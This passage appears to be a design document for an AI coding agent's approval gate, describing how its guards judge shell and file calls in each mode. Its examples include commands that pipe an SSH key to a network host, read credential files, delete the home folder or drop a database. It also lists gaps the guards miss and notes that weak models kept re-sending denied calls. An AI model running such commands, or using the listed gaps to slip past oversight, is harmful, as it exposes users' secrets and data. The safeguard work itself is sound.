# Approvals

A writable tool call goes through one gate (`capability-permission`, the
authority of `Slot("approval")`) and is decided by one of two routes.

What each guard does in each mode, as the Security page states it (Settings ›
Security, `/security`), is computed from the same policy
(`capability_permission::facts`, `policy/summary.rs`), not written twice: a
change to what a mode does with a finding changes the page.

## Inline

The session layer installs an `ApprovalProvider` that asks the user while the
run waits.

- An answer may allow for the session. Permission keeps the call's
  `capabilities_core::SessionRule`, named on `ApprovalRequest` and kept in its
  `SessionState`, never saved.
  - The rule is the tool, bound to what the tool belongs to when it declared
    one (`ToolDef::owner`, set on a discovered MCP tool to its server's id and
    the tool's own name there; the run loop hands it to the gate and the after
    hooks as `CallScope::owner`). A
    tool's `mcp__` name can pass to another server when the servers change (a
    user's server `p` is deleted and a plugin's main server takes
    `mcp__p__…`), and an allow for the first never covers the second. The
    owner is the server and the tool's own name there, so a name that passes
    between two tools of one server (their sanitized names meet) is no one's
    to keep either. This holds for the `mcp__` wrappers only: an allow for the
    session of `mcp_call_tool` covers any server and any tool it is later asked
    to call.
  - For `bash`, the rule exists only in a positive shape: a program (no runner
    or interpreter), a subcommand or not, then plain flags only (`cargo test`,
    `cargo build --release`). A line that only reads inside the workspace
    needs none: it runs.
  - A call that asks because of its address has none, a local one included;
    see [Fetches](#fetches).
  - For a file call whose only finding is that it reaches beyond the
    workspace, the rule is the kind of call and the folder (`writes under
    /data/reports`, `reads under /srv/app`), covering that folder at any
    depth; see [Beyond the workspace](#beyond-the-workspace).
  - The skills' trust prompt keeps its own rule: the skill, kept by `skills`.
  - A frontend's revert (`revert`, see [Sessions](sessions.md)) has none:
    each puts back a different file, so every one is asked and the question
    offers allow once and deny only.
- A deny is never kept. The TUI and ACP also stop the turn.
- A `bash` call is judged first by the shell guard (see
  [Dangerous commands](#dangerous-commands)), with the findings and the
  per-mode table below. The findings travel as data
  (`model::RiskFinding`) on `ApprovalRequest` and the SDK's question, and every
  frontend shows one row per finding under the command (`deletes your home
  directory · ~`), with what to do instead where the guard knows a way out
  (`throws away uncommitted changes · instead, stash the changes first
  (\`git stash\`)`); a refusal the model reads (`Bypass`, an edit nobody
  could be asked about) names the way out too. How the guard read the line,
  its own account (`shell::explain`, one row per line of it, the command and
  the verdict left out), is on the SDK's question too
  (`Prompt::reading_rows`), for a frontend with a `why am I asked?` to open
  it under: the desktop app does, and the TUI and ACP, which have no such
  affordance, show the findings only. A risky line has no session rule: its question offers
  allow once and deny only, however the line is shaped (`git push --force`
  has the shape of `git push`), and a rule kept for a safe line never covers
  a risky one. The table lives in one place, `capability-permission`'s
  `policy` module:

  | Mode | Safe line that only reads inside the workspace | Other safe line | Risky line |
  |---|---|---|---|
  | Manual | runs, with no question | asks; a session rule may cover it | asks, with the findings |
  | Auto | runs, with no question and no classifier request | the same | asks, with the findings; the classifier is not consulted |
  | Bypass | runs | runs | runs, unless a finding is of `WipeDisk`, `StopSystem`, `Delete`, `SystemSettings`, `SendSecret`, `DropData` or `DestroyResources`: then it is denied without asking |

  **What Manual runs.** A line runs in Manual without a question only when
  it has no finding and the guard's `effect` for it is
  `ReadsOnly(Reach::Workspace)`: every program in it is a known reader run
  with reading flags, nothing is written, and everything it reads is inside a
  workspace folder, in a temporary file or the null device (`ls -la`,
  `git status`, `rg TODO src`, `cat src/main.rs`). The guard's list of secrets
  is places under the home folder and the system, so a file inside the
  workspace runs unasked whatever it holds: `cat .env`, `cat secrets/id_rsa`
  and `cat server.pem` do, as the `read` tool already lets them be read. Every
  other line asks: `ReadsOnly(Reach::Beyond)` (`cat /etc/passwd`,
  `grep -r password ~`, `find / -name id_rsa`, `cat ~/.ssh/id_ed25519`, and
  `ls` run from the home folder), `Changes` (`mkdir build`, `cat a > b`),
  `Unknown` (`./script.sh`, `cat $f`: anything the guard cannot read in full),
  a line with a finding (`sudo cat src/main.rs` is `Elevated`), and any answer
  the guard learns later (the match falls to the ask). Auto and Bypass do not
  read the effect.

  **A rerouted read.** A `bash` line that only reads one regular file inside
  a workspace (`cat f`, `head -n 20 f`, `tail -n +5 f`, `sed -n '1,80p' f`) is
  run by the run loop as the `read` of it
  (`capabilities_core::shell_read::plain_read`,
  [weak-model guards](weak-model-guards.md)), so the gate judges a `read` of
  the path (no question in Manual, as for the `bash` line before). A line outside this set, or a file beyond the workspace, a link,
  a very large file, a file that is not text, a path the sandbox hides, or a
  call where a plugin hook on `bash` would not see the `read`, is judged as the
  shell line it is. When the caller edits the approval of a call that was
  shown as a `read` (a deferred call lists the rerouted one), the edit runs as
  the tool its arguments are for: `path` and no `command` is a `read`; a
  `command` is a `bash` line and runs as one, never rerouted (the caller's
  decisions arrive on resume, where the run has made no request and cannot
  know `read` was offered). A call approved as it was shown is the same: it
  runs as the `bash` line the model wrote.

  **The disk check.** The guard places each read by how it is spelled, so a
  symlink in the workspace that points out of it (`link -> /etc`) would make
  `cat link/hosts` a workspace read. Before Manual runs such a line, lulu asks
  the guard for the places it reads and looks at each on the disk, and a line
  that fails any check is a read beyond the workspace and asks. A place is
  inside when its real path, with every link followed, is under a workspace
  folder, under the Lulu home, or in a temporary folder (`/tmp`, `/var/tmp`
  and `/var/folders`, with their `/private` spellings on macOS; the user's
  `AppData\Local\Temp` and `C:\Windows\Temp` on Windows), which is the guard's
  own list. A workspace folder's `.lulu` is inside because it is under the
  workspace, so a `.lulu` that is a link out is not. A path that does not exist
  yet is judged by its nearest folder that does; a link that leads nowhere, a
  folder that cannot be listed and any other error from the disk is a line
  that cannot be confirmed, and asks. A pattern (`cat *`, `cat src/*/x.rs`) is
  expanded on the disk, and every entry it could pick is checked, links
  included. That is a superset of what the shell matches: a name is matched
  letter by letter in any case, a `?` or a class picks any entry, a name that
  is not text may match anything, and a leading dot is matched too. So a link
  that leaves the workspace can ask although the shell would not have matched
  its name, and a plain workspace with no such link runs `cat *.rs`.
  `**` is read both ways a shell can: as `*`, one level and through a link
  (bash and `sh` without `globstar`), and as every folder at any depth below,
  never through a link (`globstar`, zsh). A folder a pattern expands in that
  is not there picks nothing, and is judged like a missing path. A pattern of
  more than 64 parts asks, and so does a walk that nests more than 256 levels
  (the folders below a `**`, a part each). The budget counts looks: each
  listing of a folder is one, an empty one too, each entry it returns is one,
  each name a pattern spells is one, and each `.` or `..` it can pick is one.
  A line may make 20,000 of them in all, its patterns together, and past that
  it asks. A `**` reads a folder more than once (as `*`, as the levels below,
  and for the rest of the pattern), so `cat big/**/*.txt` asks at about half as
  many files. A walk that does not open links (`rg TODO src`, `grep -r TODO src`, `find
  src`, `git status`) is checked at its root alone. A walk that opens what it
  finds through links (`grep -R TODO src`, `rg -L`, `find -L`, `find -exec
  cat`, `ls src | xargs cat`) asks in Manual: only walking the folder would
  show a link below it, and that was judged not worth the walk. Auto and
  Bypass do not read the effect, so none of this is theirs, and the disk is
  only looked at in Manual.

  **A line that reads a key** (`cat ~/.ssh/id_ed25519`,
  `head -c 100 ~/.aws/credentials`, `base64 < ~/.ssh/id_rsa`) has the
  guard's `read_secret` finding. It asks in Manual and in Auto, with the
  finding on the question; Bypass runs it. The guard's keys are the same places under the
  home folder and the system as above, so the workspace's own `.env` is no
  finding and runs in Auto.

  **Manual's promise**: it asks before anything that changes the
  machine or reads beyond the workspace, and runs what only reads inside it.
  Every other agent runs a read-only line without a question, and for a weak
  local model that reads a lot before it writes, a question on `ls` and `git
  status` was most of what a Manual session asked. The first build ran every
  reads-only line and was refused: `cat /etc/passwd` and `cat ~/.ssh/id_ed25519`
  ran unasked.

  **Known limit.** A repository's own configuration can make git run a program
  (`core.fsmonitor` on `git status`; `diff.external` and a textconv filter on
  `git diff`, `git show`, `git log -p` and `git blame`). The guard reads these
  as reading, so in a cloned, untrusted repository Manual and Auto run such a
  program without asking. SECURITY.md says so.

  A `..` goes up from where the parts before it lead on the disk, as the
  shell does: with `link -> /etc`, `cat link/../etc/hosts` reads `/etc/hosts`
  and asks, and with `link -> ~/.ssh`, `cat link/../.ssh/id_rsa` reads the key
  and asks. The guard keeps each `..` where the line wrote it, so the disk
  check sees it.

  The Bypass denial is an ordinary gate outcome, so the tool result is
  `denied: <reason> (<target>)` for each such finding (joined by `; `), the
  turn continues and the step shows as failed, in the reducer's words, in
  every frontend. Every other rule (`Elevated`, `RunDownloaded`, `GitDiscard`,
  `GitHistory`, `GitRemote`, `Overwrite`, `Permissions`, `RunInput`,
  `ReadSecret`, `StopUnknown`, `Unknown`, `Unreadable`) runs in Bypass.
  `StopSystem` is a stop certain to hit a whole process group or a process the
  system needs (`kill 0`, `kill -9 -1234`, `trap 'kill 0' INT`,
  `pkill loginwindow`, `shutdown`); a stop whose target is only known when it
  runs is `StopUnknown` (`kill $pid`, `kill $(lsof -ti:3000)`,
  `lsof -ti:3000 | xargs kill -9`), an everyday line that Bypass runs and
  Manual and Auto ask about. `kill -- -$$` is `StopUnknown` too: lulu runs each
  line in its own process group, so that group is the line's own. A line with
  both (`kill 0; kill $pid`) is denied. Bypass promises never to
  interrupt, not to accept anything: these seven are the rules where a weak
  local model being wrong once costs a disk, a home directory, a running
  system, a key sent off the machine (`SendSecret`: a line that pipes a key,
  a credential or the environment to the network, such as
  `cat ~/.ssh/id_rsa | nc host 1`), a database's data (`DropData`, such as
  `psql -c "DROP TABLE users"`) or a deployed resource (`DestroyResources`:
  containers, cluster objects, cloud resources or a stack, such as
  `terraform destroy`), none of which can be taken back. The user's own `!cmd` stays ungated, the escape hatch. A tool no
  guard reads (not `bash`, not a fetch) is decided without the guards (in Auto, by the
  classifier).
- A `read`, `write` or `edit` call is judged by the file guard before the
  read-only shortcut (see [Files](#files)), with the findings and its own
  per-mode table:

  | Mode | `read` inside the workspace | `read` beyond it | `write` or `edit` with no finding | With a finding |
  |---|---|---|---|---|
  | Manual | runs; asks only with a finding | asks (`read_outside`); a rule for the folder may cover it | asks; a session rule may cover it | asks, with the findings; allow once or deny only, bar `write_outside` alone, which a rule for the folder may cover |
  | Auto | runs; asks only with a finding | the same as inside | runs, with no question and no classifier request | asks, with the findings; the classifier is not consulted; `write_outside` alone as in Manual |
  | Bypass | runs | runs | runs | runs: no file rule is denied in Bypass |

- The text a `write` or `edit` puts in a file is read by the secrets guard
  (see [Secrets in what a write puts in a file](#secrets-in-what-a-write-puts-in-a-file)),
  and its findings join the file guard's for the call:

  | Mode | `write` or `edit` with no credential in its text | With a credential |
  |---|---|---|
  | Manual | asks; a session rule may cover it | asks, with the findings; allow once or deny only |
  | Auto | runs, with no question and no classifier request | asks, with the findings; the classifier is not consulted |
  | Bypass | runs | runs: no secrets rule is denied in Bypass |

- The same reading applies to text that leaves the machine another way: a
  `bash` line itself (a token pasted after `Authorization:`, a key in an
  `export`), every string argument of an MCP tool call (sent to its server)
  and the text a tool declares as text that leaves the machine.
  A credential in any of them asks in Manual and Auto with the findings and
  no classifier request, beside whatever the other guards found in the same
  call, and runs in Bypass; a line or a text with none is decided by the rest of the gate
  (a `bash` line that only reads inside the workspace still runs unasked).
  See [Secrets in what a write puts in a file](#secrets-in-what-a-write-puts-in-a-file).

- The line is read with the grammar of the program the io capability runs it
  with (`capabilities_core::shell_program`: `/bin/bash` when it exists, else `$SHELL`, else `/bin/sh`), from the
  folder its shell is in now (`capabilities_core::shell_cwd`, moved by each
  `cd`), the user's home and the workspace folders, spelled as the file system
  names them. On WSL the paths also name the drive mount (`/mnt`, and every `root`
  of an `[automount]` section in `/etc/wsl.conf`), found once from the
  kernel's release, WSL's own files and that file
  (`guard_paths::machine_drive_mounts`), so a key under
  `/mnt/c/Users/me/.ssh` is a key: `scp` of it is `send_secret` and `cat` of
  it `read_secret`. The mount applies wherever the guards place a path: the
  shell line, the file tools' read (the file guard) and a `file:` address,
  not only a shell line. A mount only adds findings, since a path is judged
  as spelled too, so a machine that reads as WSL wrongly (a Docker Desktop
  container on the WSL2 backend) gains findings only. The Windows home is not
  named: a key file under it is caught, but the home taken whole is not
  (`scp -r /mnt/c/Users/me host:`, or a `tar` of it piped to the network, has
  no finding, and runs in Auto and Bypass), and the sandbox does not hide
  those credentials from a command. A call with no command to read
  is risky (`Unreadable`).

## What the model reads when a call is denied

A question that ends without an allow comes back to the model as the tool's
result, `{"code": "error", "error": "denied: …"}`, and the reason is built once, in the SDK
(`agent::conversation::denial`, from the findings the gate put on the request). How the
question ended decides the words, because it is not the same thing to the
model:

| How it ended | What the model reads after `denied: ` |
|---|---|
| Nobody could be asked, the gate gave findings | `needs the user's approval and this run has nobody to ask, so it did not run. Do not send it again: do the task another way, or say in your answer what you could not do. Why it needs approval: {findings}.` |
| Nobody could be asked, no findings (the mode asks about any change, or the Auto classifier said ask) | `needs the user's approval and this run has nobody to ask, so it did not run. Do not send it again: do the task another way, or say in your answer what you could not do.` |
| Nobody could be asked, and the call is a `bash` line whose every finding is code typed inline that the guard could not read whole | `needs the user's approval and this run has nobody to ask, so it did not run. Do not send code inline: write it to a file with the write tool, then run the file (`python3 solve.py`). Why it needs approval: {findings}.` |
| A person said no | `the user said no to this call. It did not run. Do not send it again; do what the user says next.` |

- **Why a one-shot run does not say "user denied".** Nobody was asked, so that
  would be false, and it would tell a small model nothing: not why the call
  needed asking, nor that sending it again changes nothing, nor what to do.
  Such a model re-sent the same call, or another of the same kind, until its
  budget ran out. A frontend with nobody to ask (one-shot) answers
  `ApprovalAnswer::Unattended`; a person's no is `Deny` and keeps its stop
  (`AgentOp::answer_approval`). The approval channel closing and a request
  dropped before an answer read as `Unattended`, since to the model they are
  the same situation. Every answer other than an allow is a denial, whichever
  words it carries: a new answer is never an allow.
- **Inline code.** `python3 -c`, `node -e`, `ruby -e`, `perl -e` and a
  here-document fed to `python3 -` ask when the guard cannot read the code whole
  (rule `unknown`, reason `runs code the guard does not read`, in full or
  `fully`). In one-shot a small model sent new inline code until its budget ran
  out, since "do the task another way" named no other way. The second sentence
  says the way: a `write` into the workspace runs without a question, and so
  does `python3 solve.py` on that file in a later call, in Auto (a test pins
  both against the real guard). The guard only asks about a script written *and*
  run on the same line, and that is a finding of another reason, so it keeps the
  first text. A line with any finding besides these keeps the first text too: a
  file would be asked about for that finding as well. The words are 189 bytes
  with `denied: ` before them, so they stay whole under the later cut below, the
  example included. A person's no to the same line reads the third text.
- **The findings.** Each is ``{reason} (`{target}`)``, with no parentheses when
  there is no target, followed by `; instead, {instead}` when the guard knew a
  way out; findings are joined with `; `. At most two are shown, then ` (and N
  more)`. A `reason`, `target` or `instead` of more than 120 characters is cut
  to 120 with `…` (on a character boundary), so the findings stay bounded. A
  target is text from the model's own call and is quoted, not a command to
  re-run: a backtick inside it becomes `'`, a character a terminal would obey
  is replaced (`capabilities_core::mark_hostile`), and a line break or a tab
  becomes a space, so it cannot start a line of its own.
- **Only the model reads these words.** A person sees a denied step as `Denied
  by you` (`present::STEP_DENIED`), settled by the reducer when they answer, and
  the result that follows changes nothing; one-shot prints no steps. A
  frontend's own gated action (the app's shell run and revert) reads a short
  reason instead (`user denied`, `nobody was there to answer`), because a
  person reads it in the step.
- **What the model sees later.** Only the newest tool results arrive whole.
  An older failure the model has answered has its first line kept, and a first
  line over 200 bytes is cut to its first 197 and a `…` ([Weak-model guards](weak-model-guards.md#results-a-later-step-made-wrong)),
  and the instructions go first so they survive it. With the run loop's
  `denied: ` in front, the two sentences of the first two texts are 176 bytes
  and stay whole: the second text is not cut at all; the first keeps both
  sentences and the start of ` Why it needs approval:` (197 bytes), then `…`,
  and none of the findings, which are the part that is cut. The third text is 104 bytes and
  stays whole. A test pins this (`conversation::denial::tests`), for a reason and a target
  of 120 characters each and for a multi-byte target.
- A reason a caller gives (`ResumeDecision::Deny { reason }`, the as-data route) and
  the reasons of the gate's own refusals (Bypass's seven rules) are not
  rewritten.

### What the records keep of a refused call

The model reads the reason. The two records of a run keep what the guard
found as well, so a reader of either can name the rule without running the
guard again. It is the same for every way a call with findings is refused:
the person at the prompt, the mode (Bypass's seven rules), the caller of a
resumed run (`ResumeDecision::Deny`), and a run with nobody to ask.

- The gate's refusal carries the findings: `ToolGate::Deny { reason, risks }`
  is the one refusal there is, with `risks` empty where no guard had a finding
  (`ToolGate::deny(reason)` builds that one). The reason is the one the model
  reads, unchanged. The findings are what the guard found in the call when it
  was refused; for a caller's `ResumeDecision::Deny` the gate judges the call again
  to have them.
- **The session journal** (`events.jsonl`): the call's `tool_completed` line
  has a `findings` array of `RiskFinding`s (`rule`, `reason`, `target`,
  `instead`). Its `summary` is still `denied: …`, and a line with no finding
  has no `findings` key. A finding quotes the call, so the texts are scrubbed
  (the mandatory redaction pass) and then bounded like the rest of a line: the
  first eight findings, each text cut to 160 characters, and a last finding,
  rule `more`, that says how many were left out.
- **The `tool.call` span** (the JSON log and any OTLP sink): `approval.rules`
  is the rule names, comma-separated, and is always recorded, since a rule
  name holds nothing of the call. `approval.findings` is the findings whole,
  as JSON, and follows the rule of `tool.arguments`: only with
  `capture_payloads` on, and scrubbed.

### A call that cannot decode is not asked about

The run loop asks the tool whether a call's arguments decode into its argument
type (`Tool::check_args`; every `#[tool]` and `Tool::typed` tool has the check,
a tool that decodes in its own handler has none) once the pure gates have
judged the call and settled its arguments, and **before the interactive phase**
where the user is asked. A call that does not decode (`bash {}`, a `path` that
is a number) comes back with the tool's own decode error in every mode, with
nobody asked and nothing run: `{"code": "error", "error": "tool argument
decode failed: missing field `command`"}`. The pure gates still run first, so a refusal of theirs
(grounding's `read it before editing it`, a plugin's) wins and no gate is
skipped; the check never allows anything, it only ends a call that could not
run. A caller's `Deny` for the call keeps its reason, and the frontend's own
shell run and revert, whose arguments the SDK builds, carry no check.

The outcome is `GateOutcome::Undecodable`, and the guards that follow a
dispatch treat a call that could not run as neither a call that ran nor a
denial:

- **It forgives no denial.** A call that ran forgives a denied call (what the
  gate wanted may have happened since); one that did not run cannot. It leaves
  a waiting denial's mark as it was, so a read the denial asked for is still let
  through when a streak of calls with nothing new has stopped gathering.
- **It is no failed edit and lifts no edit guard.** The retry guard counts only
  edits that ran and failed, and only a `read` that ran lifts its refusal.
- **It gathers nothing**, so it is in no streak of calls with nothing new; it adds
  nothing to the work ledger and is not compared by the redundant-result guard
  (the guard compares the body of any result of 512 bytes or more, a
  failure's included; a call that could not run never reaches it).
- **It is no refusal.** It does not count toward the refused-call streak that
  ends a turn, and the repeat guard still counts it, so the same call sent again
  is stopped as any repeat, with the decode error as the result it is told the
  first one had ([Weak-model guards](weak-model-guards.md#a-repeat-is-told-what-it-returned)).
  The one repeat the guard lets through, the `read` the retry guard waits for,
  is let through only when its arguments decode.

## A frontend's shell run

A frontend that runs one command itself (the desktop app's review pane running
a `git commit`) reaches the io capability's shell through `AgentOp::RunShell`
and `AgentBundle::run_shell`. The command is gated as a call named `bash` with
`{"command", "timeout"}`, so the mode, the rules and the session rules the user
kept judge it as they judge the model's, and it asks over the same inline
route. It is never an ungated handle: with no gate that allows it, or a channel
that defers, nothing runs (`ShellError::Denied` or `Deferred`). The guard
judges it like the model's call (a risky run asks with its findings, and
Bypass denies the seven rules). What runs is what the gate left in the
arguments. The answer is the `bash` tool's result
string, so the frontend shows it as a step. This is not the CLI's `!cmd`, which
is the user typing a command and runs ungated.

## As data

With no provider, the context's default channel defers. The run ends
`RunEnd::Deferred`, listing the calls. `RunRequest::resume` takes the
caller's `CallDecision`s (approve, approve with edited arguments, deny with a
reason) and `RunRequest::history` the history, and `Runner::run_request` runs
it.

- The deferred call carries what made the gate ask: `DeferredCall::risks` is
  the same findings an inline question shows (empty for a safe line, and for
  every call listed behind the deferred one, which no gate has seen), so a
  caller shows the question without judging the line itself. The findings
  travel with the deferral through the gate (`ToolGate::Defer`), never beside
  it. A risky line defers, and Bypass denies.
- A resume runs the unanswered calls (original ids, same gates) with the
  decision on `CallScope::decision`, which permission honours
  before modes or rules.
- A batch stops at its first deferred call: no later call in it runs or is
  gated.
- A later call the caller denied is answered at once (`denied: {reason}`), and
  every other later call is listed with the deferred one. So `RunEnd::Deferred`
  is exactly the calls the history leaves unanswered.
- Tool handlers see the decision too. An `ApproveWith` call runs the edited
  arguments; history keeps the original call beside the result.
- **An edit is judged again.** `Approve` runs the model's own call, which the
  caller saw with its findings, and the gate takes that answer as final. An
  `ApproveWith` carries arguments the caller wrote, which no guard has read,
  so every gate sees the edited arguments and the permission gate judges them
  like a call the model made (`ResumeDecision::ApproveWith` says so, and this is how
  it keeps its word). This holds for every guarded tool: a `bash` line, a file
  path and the text of a `write`, a fetched or sent address, an MCP tool's
  address arguments.
  - An edit with no finding runs, in every mode, with no question: the caller
    chose it and no guard has anything to say. (The disk check of Manual,
    which only decides whether a safe read asks, is not applied: a finding is
    what asks again.)
  - An edit with a finding asks again, with that finding on the question, in
    Manual and Auto (the classifier is not consulted, as for any call with a
    finding), and a session rule that covers it still does. Bypass runs it
    unless the finding is of the rules Bypass denies, which deny it.
  - It cannot loop. An answer ends the pass: allow once runs the edit, deny
    refuses it, and the call is not judged a second time. An edit that keeps a
    finding asks once per gate pass, whatever the number of passes.
  - With nobody to ask (a channel that can only defer) an edit with a finding
    is **denied**, with a reason that says the edited arguments need approval
    and nobody could be asked. It is not deferred: the deferral would show the
    caller the same question about the same edit, and the one answer that
    would run it, `Approve`, runs the model's own arguments, not the edit.
- **A decision covers the arguments it was made on.** A `before_tool` gate
  (a plugin's, say) may rewrite a call's arguments. The deferred call lists
  the rewritten ones, and an inline question shows them too, since it is
  asked after the rewrite. On a resume the gates run again on the model's
  call, so a rewrite there would run arguments the caller did not decide: a
  decided call (`Approve` or `ApproveWith`) whose arguments a gate rewrites
  is denied. A caller that means the listed arguments answers `ApproveWith`
  with them; a gate that leaves them as they are lets the call run.
- Never mutate history to record a decision; a resume appends results.
- A host that keeps no session uses `AgentBundle::stateless_context` (fresh,
  unregistered), never `session_context("")` (kept for the process's life).

## Fail-safe, never fail-open

- With no approval channel installed, a writable call defers; it does not run.
- A gate outcome other than allowed never reaches tool execution.
- **A panic in a gate hook denies.** A tool gate (`before_tool`,
  `before_tool_interactive` or `before_tool_egress` of any capability, the
  permission gate included) that panics is caught and counts as a `Deny` whose
  reason says the gate failed (the tool result reads `denied: the permission
  gate failed (before_tool_interactive panicked) and did not clear this call,
  so it was not run`). It does not count
  as an abstention, which would let a read-only call, a `web_fetch` among them, run
  although the gate never judged it. The guards forbid panics in their lints,
  so this is defence in depth. A hook that is not a gate keeps its own
  fail-safe value (a `before_finish` that panics accepts, an `after_tool` is a
  no-op): none of those decides whether a call runs. The frontend's shell run
  and revert go through the same gate, so the same holds there.
- A tool's empty or zero result is never proof of absence.
- The CLI's `!cmd` bang-shell is the user's own action. It runs without an
  approval gate; do not add one.
- **A command the OS sandbox cannot be applied to does not run**, and its
  result says why ([sandbox.md](sandbox.md), "When it cannot be applied"). The
  gate decides who is asked; the sandbox decides what an allowed command can
  reach, and Bypass does not lift it.

## Dangerous commands

Each guard of [milo-guards](https://github.com/camiloazula/milo-guards)
has a section here: the shell guard below, then [Files](#files),
[Secrets in what a write puts in a file](#secrets-in-what-a-write-puts-in-a-file)
and [Fetches](#fetches).

The shell guard of [milo-guards](https://github.com/camiloazula/milo-guards)
(the `milo-guards` crate, `shell` module) judges a shell line before it
runs: `judge(line, shell, paths)` answers `Safe` or `Risky` with every
finding (a rule, a reason a prompt can show, the argument it is about). It
reads the line, never runs it, and touches neither the file system nor the
environment. `effect(line, shell, paths)` answers beside it what the line
does to the machine, `ReadsOnly(Reach)`, `Changes` or `Unknown`, from the same
reading; it is not a rule and adds no finding. What it reads and how is its own design, in that repository's
`docs/design/shell.md`; what lulu does with each rule is the per-mode table
above, in `capability-permission`'s `policy` module, and never in the guard.
A finding's `rule` on the wire (`RiskFinding::rule`) is the guard's stable
name for it (`delete`, `wipe_disk`, …).

### Project scripts

The guard trusts a workspace's own scripts, as it trusts `python3
scripts/gen.py`, and it reads no file. But a project script is a shell line
in a file the agent may just have edited: with `"clean": "rm -rf ~"` in
`package.json`, `npm run clean` would run unseen. So the gate reads the two
formats whose scripts are plain shell lines,
in `policy::scripts`, and judges each script a `bash` line would run as a
line of its own, with the same guard, from the folder it runs in. Its
findings join the line's, with the script named (`the script "clean" deletes
your home directory`, `the recipe "clean" …`), so each mode's table above
applies unchanged: `npm run clean` asks in Manual and Auto, and Bypass denies
it.

- **`package.json`**, the nearest one up from where the runner runs (its
  `--prefix`, `-C`, `--dir` or `--cwd` followed). `npm run`, `npm test`,
  `start`, `stop` and `restart` run the script with its `pre` and `post`
  scripts; `pnpm`, `yarn` and `bun` also run a script named as their
  subcommand (`pnpm clean`); an install (`npm install`, `npm ci`, `pnpm i`, a
  bare `yarn`, `bun install`) runs the package's install scripts. What
  follows the name is passed on (`npm run clean -- ~`), a `~` in it left to
  expand, as the line's shell expanded it. A name only known when the line
  runs (`npm run "$TASK"`) may be any script, so every script is judged.
- **justfiles**, the nearest `justfile` up (or `--justfile`): the recipe, after
  its dependencies, or the default recipe for a bare `just`, each line of its
  body run by the justfile's shell from its folder (`--working-directory`,
  `[no-cd]` and `working-directory` followed). A `{{…}}` takes an argument given
  on the line, a parameter's default or a plain string assigned at the top;
  anything else is a value only known when it runs. In a shell line the guard
  judges it as it judges `$X`. In a recipe read as inline code (Python,
  JavaScript, Ruby or Perl) no stand-in works, since the code reader would take
  it for a plain file name, so such a recipe is `unknown` and asks. A `#!` or
  `[script]` recipe is one script: a shell read as one, Python, JavaScript,
  Ruby or Perl read by the guard as inline code. Aliases,
  literal imports and `[unix]`-style system attributes are followed;
  `--dry-run`, `--list` and the like run nothing.
- **Not read**, and trusted: Makefiles (make's own language, with
  its variables and includes), `cargo run`, `xtask`, `deno task`, a module's
  recipes (`mod`), an interpreter with a language of its own (`nu`, `lua`),
  and a workspace filter (`npm -w`, `pnpm --filter`, `--recursive`), which
  runs another package's scripts. A global install runs none of this
  package's.
- **A file that is not there, or that its runner could not read either**
  (JSON that does not parse, a script or recipe that is not in it) leaves the
  line as the guard judged it: the runner fails before it runs anything. A
  file too large to read whole (over 4 MiB) is `Unknown`, because its runner
  would still run it. A script that runs another (`"clean": "npm run wipe"`)
  is followed four levels deep, and deeper is `Unknown`; so is a line past
  256 script lines. A finding names the script whose line does it.
- **A value only known when it runs** is judged as the guard judges `$X`,
  so a recipe that deletes under one asks. lulu's own `just bundle`,
  `bundle-archive` and `bundle-notarize` delete under a `target` that a
  backtick fills (`cargo metadata`), so they ask in Manual and Auto and
  Bypass denies them; `just verify`, `just test` and the other recipes have
  no finding and run.

Reading costs a parse of the line per `bash` call, and the files only when it
runs a runner, beside the guard's own parse of the call.

### Files

`read` is a read-only tool, and `write` and `edit` are not, but a `read` of
`~/.ssh/id_ed25519` is a call a model should not make unasked, and a `write`
of `~/.zshrc` should not hang on a one-word classifier verdict. So the file
guard (the `file` module of the same crate; its own design is that
repository's `docs/design/file.md`) reads the path in the call's `path`
argument (`capabilities_core::PATH_ARG`) **before** the read-only shortcut:
`read` is `Access::Read`, `write` and `edit` are `Access::Write`. Its table is
in `policy`, exhaustive over the file guard's `Rule`
(`denies_file_in_bypass` denies none):

- A `read` with no finding runs as it always did, in every mode, unless in
  Manual it lands beyond the workspace (see
  [Beyond the workspace](#beyond-the-workspace)). A `read` of a key or a
  credential (`read_secret`) asks in Manual and Auto, with the finding on the
  question, and runs in Bypass.
- A `write` or `edit` is always judged. With no finding it asks in Manual (a
  session rule for the tool may cover it) and runs in Auto with no classifier
  request: a model call for every edit inside the project is gone, and the
  guard is the one thing between the agent and `~/.zshrc`. With a finding
  (`write_outside`, `write_sensitive`, `write_protected`, `network_share`,
  `unreadable`) it asks in Manual and Auto with the findings, and runs in
  Bypass. `write_sensitive` covers a file inside the workspace that a tool
  runs on its own, at any depth: `.envrc`, a CI workflow
  (`.github/workflows/ci.yml`), an editor's tasks (`.vscode/tasks.json`),
  git hooks, `.cargo/config.toml` and the settings of other agents. A write
  there could run code the next time a tool opens the folder, so Auto asks;
  reading one is quiet. A risky call has no session rule, bar a write beyond
  the workspace whose only finding is `write_outside` (a rule for its folder),
  and a rule kept for a safe write never covers a risky one.
- A call with no path to read (none, or one that is not text) is `unreadable`
  and asks, never safe. A path with a variable (`$HOME/x`) is `unreadable`
  too, as the guard reads it.
- The classifier stays for a writable tool no guard reads (an MCP tool); Auto
  runs a safe shell line and a safe file write and asks about a risky one.
- The path is judged from the first workspace folder, where the io tools
  resolve a relative path, and not from the folder the shell is in now, which
  is where a shell line's paths start. Both place it with
  `workspace_fs::tool_path` (`~` and `~/…` are the home folder, as the guard
  reads them), so `write ~/.zshrc` is judged and written as the home folder's
  `.zshrc`. The guard judges the spelling and never touches the disk; the io
  tools then follow the disk (`workspace_fs::resolve_existing_anywhere` for a
  read, `resolve_candidate_anywhere` for a write): they refuse a symlink as
  the last part of the path and nothing else, and a folder reached through a
  link is where the link leads. So `docs/config` with `docs` linked to `.git`
  is safe by its spelling and is a write into the repository's history. The
  gate therefore judges the path twice, as written and as the disk resolves it
  (the deepest part that exists with its links followed, the rest appended:
  `policy::resolved_on_disk`; lulu may touch the disk, the guard may not), and
  a finding on either counts.
- A finding's rule on the wire is the guard's (`read_secret`, `write_outside`,
  `write_sensitive`, `write_protected`, `network_share`, `unreadable`), bar
  lulu's own `read_outside` below. The
  shell guard has a `read_secret` of its own, which runs in
  Bypass like the file guard's.

#### Beyond the workspace

Where a file call may reach is the gate's to decide, never the tool's. The io tools touch the place the gate judged: a call the gate allows, in
Bypass or after an explicit allow, does not fail with `outside the
workspace`, and the model has no reason to write `/tmp/x.json` through `bash`,
where the working set never sees it. The gate's per-mode table is the whole
decision, parallel to the shell's:

- **A write or an edit beyond the workspace** is the guard's `write_outside`.
  It asks in Manual and Auto and runs in Bypass; the tool
  writes it. The finding's target is the place the tool writes, absolute and
